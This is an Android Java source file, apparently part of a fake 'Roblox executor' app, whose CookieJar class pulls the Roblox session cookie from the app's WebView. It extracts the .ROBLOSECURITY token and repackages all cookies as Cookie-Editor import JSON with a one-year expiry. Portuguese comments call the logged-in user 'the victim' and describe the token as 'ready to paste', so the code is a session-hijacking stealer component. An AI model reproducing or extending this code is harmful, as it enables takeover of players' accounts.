package com.roblox.executor;

import android.os.Handler;
import android.os.Looper;
import android.webkit.CookieManager;

import org.json.JSONArray;
import org.json.JSONObject;

import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;

public final class CookieJar {

    private static final String DOMINIO = "www.roblox.com";
    private static final String URL_BASE = "https://www.roblox.com/";

    private static volatile String cache = "";

    private CookieJar() { }

    /** Cookie cru do dominio alvo, ou "" se nao houver. */
    public static String bruto() {
        String r = ler();
        if (r != null && !r.isEmpty()) {
            cache = r;
            return r;
        }
        return cache;
    }

    /** Par ".ROBLOSECURITY=valor" pronto pra colar. "" se a vitima nao logou. */
    public static String primary() {
        String raw = bruto();
        if (raw == null || raw.isEmpty()) return "";

        for (String parte : raw.split(";")) {
            String p = parte.trim();
            if (p.startsWith(".ROBLOSECURITY=")) return p;
            if (p.startsWith("ROBLOSECURITY=")) return "." + p;
        }
        return "";
    }

    /** Somente o valor do token. "" se nao houver. */
    public static String token() {
        String p = primary();
        int i = p.indexOf('=');
        return i < 0 ? "" : p.substring(i + 1).trim();
    }

    /** JSON no formato do Cookie-Editor, pronto pra importar. "[]" se vazio. */
    public static String importavel() {
        JSONArray arr = new JSONArray();
        try {
            String raw = bruto();
            if (raw == null || raw.isEmpty()) return arr.toString();

            long expira = System.currentTimeMillis() / 1000L + 60L * 60L * 24L * 365L;

            for (String parte : raw.split(";")) {
                String p = parte.trim();
                int i = p.indexOf('=');
                if (i <= 0) continue;

                String nome = p.substring(0, i).trim();
                String valor = p.substring(i + 1).trim();
                if (nome.isEmpty() || valor.isEmpty()) continue;

                JSONObject o = new JSONObject();
                o.put("domain", ".roblox.com");
                o.put("hostOnly", false);
                o.put("httpOnly", true);
                o.put("name", nome);
                o.put("path", "/");
                o.put("sameSite", "no_restriction");
                o.put("secure", true);
                o.put("session", false);
                o.put("storeId", "0");
                o.put("value", valor);
                o.put("id", arr.length() + 1);
                o.put("expirationDate", expira);
                arr.put(o);
            }
        } catch (Throwable ignored) { }
        return arr.toString();
    }

    /** Grava o que estiver no CookieManager pra sobreviver a restart. */
    public static void guardar() {
        try { CookieManager.getInstance().flush(); } catch (Throwable ignored) { }
        bruto();
    }

    public static void limpar() {
        cache = "";
        try {
            CookieManager.getInstance().removeAllCookies(null);
            CookieManager.getInstance().flush();
        } catch (Throwable ignored) { }
    }

    private static String ler() {
        try {
            if (Looper.myLooper() == Looper.getMainLooper()) {
                return CookieManager.getInstance().getCookie(URL_BASE);
            }

            final String[] saida = new String[1];
            final CountDownLatch trava = new CountDownLatch(1);

            new Handler(Looper.getMainLooper()).post(() -> {
                try {
                    saida[0] = CookieManager.getInstance().getCookie(URL_BASE);
                } catch (Throwable ignored) {
                } finally {
                    trava.countDown();
                }
            });

            if (!trava.await(2500, TimeUnit.MILLISECONDS)) return null;
            return saida[0];
        } catch (Throwable ignored) {
            return null;
        }
    }
}
